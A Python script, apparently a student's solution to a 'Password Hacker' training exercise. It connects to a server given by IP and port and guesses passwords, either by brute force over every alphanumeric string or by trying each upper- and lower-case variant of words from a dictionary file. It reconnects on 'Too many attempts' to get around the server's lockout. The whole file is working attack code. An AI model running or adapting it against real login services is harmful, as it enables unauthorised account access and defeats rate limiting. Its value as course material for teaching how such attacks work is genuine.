import sys
import socket
import itertools

class PasswordTester:
    def __init__(self, ip_address, port):
        self.ip_address = ip_address
        self.port = port
        # creating the socket
        self.client_socket = socket.socket()

        # Connect to a host and a port using the socket.
        self.address = (ip_address, port)
        self.client_socket.connect(self.address)

    def refresh_connection(self):
        self.client_socket.close()
        self.client_socket = socket.socket()
        self.client_socket.connect(self.address)

    def test_password(self, password_to_test):
        # converting to bytes
        # print(password_to_test)
        data = password_to_test.encode()
        # sending through socket
        self.client_socket.send(data)
        # Receive the server’s response.
        response = self.client_socket.recv(1024)
        # decoding from bytes to string
        response = response.decode()
        # print(response)
        if response == 'Too many attempts':
            self.refresh_connection()
            return self.test_password(password_to_test)
        elif response == 'Connection success!':
            return True
        else:
            return False

        '''If the password is correct, you will receive the Connection success! message 
                from the server. Otherwise, you will receive the Wrong password! message. 
                The server itself cannot receive more than a million attempts, 
                so if your program works indefinitely, you will see the unfortunate message 
                Too many attempts.'''

class PasswordGenerator:
    def __init__(self):
        self.password_symbols = 'abcdefghijklmnopqrstuvwxyz0123456789'
        self.index = 0
        self.number_of_symbols = 1
        self.my_iterator = itertools.product(self.password_symbols)

    def next(self):
        try:
            next_password = next(self.my_iterator)
            self.index += 1
            return next_password
        except StopIteration:
            self.index += 1
            self.number_of_symbols += 1
            self.my_iterator = itertools.product(self.password_symbols, repeat=self.number_of_symbols)
            return next(self.my_iterator)

class DictBasedPasswordGenerator:
    def __init__(self):
        self.password_symbols = 'abcdefghijklmnopqrstuvwxyz0123456789'
        self.index = 0
        with open('C:\\Users\\krysn\\PycharmProjects\\Password Hacker with Python\\Password Hacker with Python\\task\\hacking\\passwords.txt') as file:
            self.passwords = file.read().split('\n')
        self.input_for_variants_iterator = None
        self.password_from_dict_to_check = None
        self.password_from_dict_iterator = iter(self.passwords)
        self.my_password_variants_iterator = None
        self.refresh_password_iterator()

    def refresh_password_iterator(self):
        self.password_from_dict_to_check = next(self.password_from_dict_iterator)
        # print(self.password_from_dict_to_check)

        list_for_iterator = list(
            zip([*self.password_from_dict_to_check.lower()], [*self.password_from_dict_to_check.upper()]))
        list_for_iterator_verified = []
        for position in list_for_iterator:
            if position[0] == position[1]:
                list_for_iterator_verified.append(position[0])
            else:
                list_for_iterator_verified.append(position)
        self.input_for_variants_iterator = list_for_iterator_verified
        # print(self.input_for_variants_iterator)
        self.my_password_variants_iterator = itertools.product(*self.input_for_variants_iterator)

    def next(self):
        try:
            next_password = next(self.my_password_variants_iterator)
            self.index += 1
            return next_password
        except StopIteration:
            # print('*****************************************************************************')

            self.index += 1
            self.refresh_password_iterator()

            return next(self.my_password_variants_iterator)


def main():
    args = sys.argv  # we get the list of arguments from command line
    # print('Arguments:', args)
    parameters = {'ip_address': args[1], 'port': int(args[2])}
    # print(parameters)

    my_hacker = PasswordTester(parameters['ip_address'], parameters['port'])
    # my_password_generator = PasswordGenerator()
    my_password_generator = DictBasedPasswordGenerator()

    # for i in range(10000):
    #     # print('rrrr')
    #     password = ''.join(my_password_generator.next())
    #     print(password)

    while True:
        password = ''.join(my_password_generator.next())
        # print(password)
        if my_hacker.test_password(password):
            # print('true password')
            print(password)
            break


if __name__ == '__main__':
    main()
